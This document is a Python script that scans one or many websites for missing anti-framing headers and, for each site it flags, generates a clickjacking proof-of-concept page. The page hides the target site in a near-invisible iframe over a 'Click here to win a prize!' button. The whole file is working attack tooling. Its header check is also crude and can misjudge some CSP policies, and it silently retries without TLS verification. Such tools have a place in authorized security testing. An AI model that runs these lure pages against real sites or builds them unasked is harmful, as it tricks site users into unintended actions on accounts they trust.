#!/usr/bin/env python3
"""
Clickjacking Vulnerability Tester & PoC Generator
Fully English · Linux-friendly · Command-line only
"""

import argparse
import os
import sys
import re
from urllib.parse import urlparse
from pathlib import Path

try:
    import requests
except ImportError:
    print("[-] Missing dependency: requests")
    print("    Install with:  pip install requests")
    sys.exit(1)


# ---------------------------------------------------------------------------
# Colors (ANSI)
# ---------------------------------------------------------------------------
class Color:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    BOLD = "\033[1m"
    END = "\033[0m"


def info(msg):    print(f"{Color.CYAN}[*]{Color.END} {msg}")
def success(msg): print(f"{Color.GREEN}[+]{Color.END} {msg}")
def warning(msg): print(f"{Color.YELLOW}[!]{Color.END} {msg}")
def error(msg):   print(f"{Color.RED}[-]{Color.END} {msg}")


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------
def normalize_url(target: str) -> str:
    """Ensure the target has a scheme."""
    target = target.strip()
    if not target:
        return ""
    if not target.startswith(("http://", "https://")):
        target = "https://" + target
    return target.rstrip("/")


def domain_from_url(url: str) -> str:
    """Extract a safe folder name from the URL."""
    parsed = urlparse(url)
    host = parsed.netloc or parsed.path
    # Remove port and make filesystem-safe
    host = host.split(":")[0]
    host = re.sub(r"[^\w\.-]", "_", host)
    return host.lower()


def is_vulnerable(headers: dict) -> tuple[bool, str]:
    """
    Determine if the site is vulnerable to clickjacking.
    Returns (vulnerable: bool, reason: str)
    """
    xfo = headers.get("X-Frame-Options", "").lower().strip()
    csp = headers.get("Content-Security-Policy", "").lower()

    # Check X-Frame-Options
    if xfo in ("deny", "sameorigin"):
        return False, f"X-Frame-Options: {xfo.upper()}"

    # Check CSP frame-ancestors
    if "frame-ancestors" in csp:
        # Extract the directive value
        match = re.search(r"frame-ancestors\s+([^;]+)", csp)
        if match:
            value = match.group(1).strip()
            # 'none' or 'self' (without other origins) blocks framing
            if value in ("'none'", "'self'"):
                return False, f"CSP frame-ancestors: {value}"
            # If it contains * or specific origins it may still allow framing
            # from our PoC domain → treat as potentially vulnerable
            if "*" in value or "http" in value:
                return True, f"CSP frame-ancestors allows framing: {value}"
            # Safe default when only 'self' / 'none' style is present
            return False, f"CSP frame-ancestors: {value}"

    # No protection found
    return True, "No X-Frame-Options and no CSP frame-ancestors"


def generate_poc(target_url: str, output_path: Path) -> None:
    """Create a classic invisible-iframe clickjacking PoC."""
    poc = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Clickjacking PoC - {target_url}</title>
    <style>
        body {{
            margin: 0;
            padding: 0;
            font-family: Arial, sans-serif;
            background: #f0f0f0;
        }}
        .overlay {{
            position: absolute;
            top: 180px;
            left: 420px;
            z-index: 1;
            background: #ff4444;
            color: white;
            padding: 15px 30px;
            border-radius: 8px;
            font-size: 20px;
            font-weight: bold;
            cursor: pointer;
            box-shadow: 0 4px 12px rgba(0,0,0,0.3);
        }}
        iframe {{
            position: absolute;
            top: 0;
            left: 0;
            width: 1000px;
            height: 800px;
            opacity: 0.0001;   /* almost invisible but still clickable */
            z-index: 2;
            border: none;
        }}
        .info {{
            position: absolute;
            top: 20px;
            left: 20px;
            background: white;
            padding: 15px;
            border-radius: 6px;
            box-shadow: 0 2px 8px rgba(0,0,0,0.15);
            max-width: 400px;
            z-index: 0;
        }}
    </style>
</head>
<body>
    <div class="info">
        <h3>Clickjacking Proof-of-Concept</h3>
        <p><strong>Target:</strong> {target_url}</p>
        <p>The red button is covered by an invisible iframe of the target site.</p>
        <p>When a victim clicks the button they actually interact with the framed page.</p>
    </div>

    <div class="overlay">Click here to win a prize!</div>

    <iframe src="{target_url}"></iframe>
</body>
</html>
"""
    output_path.write_text(poc, encoding="utf-8")


def test_target(url: str, output_dir: Path, timeout: int = 10) -> None:
    """Test one target and generate PoC if vulnerable."""
    info(f"Testing: {url}")

    try:
        resp = requests.get(
            url,
            timeout=timeout,
            allow_redirects=True,
            headers={
                "User-Agent": "Mozilla/5.0 (compatible; ClickjackingTester/1.0)"
            },
            verify=True,          # set to False only if you really need it
        )
        final_url = resp.url
        headers = {k: v for k, v in resp.headers.items()}

    except requests.exceptions.SSLError:
        warning(f"SSL error on {url} – retrying without verification")
        try:
            resp = requests.get(
                url,
                timeout=timeout,
                allow_redirects=True,
                headers={"User-Agent": "Mozilla/5.0 (compatible; ClickjackingTester/1.0)"},
                verify=False,
            )
            final_url = resp.url
            headers = {k: v for k, v in resp.headers.items()}
        except Exception as e:
            error(f"Failed: {e}")
            return
    except Exception as e:
        error(f"Request failed: {e}")
        return

    vulnerable, reason = is_vulnerable(headers)

    if vulnerable:
        success(f"VULNERABLE → {reason}")
        folder_name = domain_from_url(final_url)
        target_folder = output_dir / folder_name
        target_folder.mkdir(parents=True, exist_ok=True)

        poc_file = target_folder / "clickjacking_poc.html"
        generate_poc(final_url, poc_file)
        success(f"PoC saved → {poc_file}")
    else:
        print(f"    {Color.GREEN}Protected{Color.END} → {reason}")


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    parser = argparse.ArgumentParser(
        description="Clickjacking vulnerability tester & PoC generator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python clickjacking_tester.py example.com
  python clickjacking_tester.py https://target.com
  python clickjacking_tester.py -f domains.txt
  python clickjacking_tester.py -f domains.txt -o results/
        """,
    )
    parser.add_argument(
        "target",
        nargs="?",
        help="Single domain or URL to test",
    )
    parser.add_argument(
        "-f", "--file",
        help="File containing list of domains (one per line)",
    )
    parser.add_argument(
        "-o", "--output",
        default="clickjacking_results",
        help="Output directory for PoCs (default: clickjacking_results)",
    )
    parser.add_argument(
        "-t", "--timeout",
        type=int,
        default=10,
        help="HTTP request timeout in seconds (default: 10)",
    )

    args = parser.parse_args()

    if not args.target and not args.file:
        parser.print_help()
        sys.exit(1)

    output_dir = Path(args.output)
    output_dir.mkdir(parents=True, exist_ok=True)

    targets = []

    if args.target:
        targets.append(args.target)

    if args.file:
        try:
            with open(args.file, encoding="utf-8") as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        targets.append(line)
        except FileNotFoundError:
            error(f"File not found: {args.file}")
            sys.exit(1)

    if not targets:
        error("No targets provided")
        sys.exit(1)

    print()
    info(f"Loaded {len(targets)} target(s)")
    info(f"Results will be saved under: {output_dir.resolve()}")
    print("-" * 60)

    for raw in targets:
        url = normalize_url(raw)
        if not url:
            continue
        test_target(url, output_dir, timeout=args.timeout)
        print()

    print("-" * 60)
    success("Scan finished")
    info(f"Check the folder '{output_dir}' for any generated PoCs")


if __name__ == "__main__":
    main()
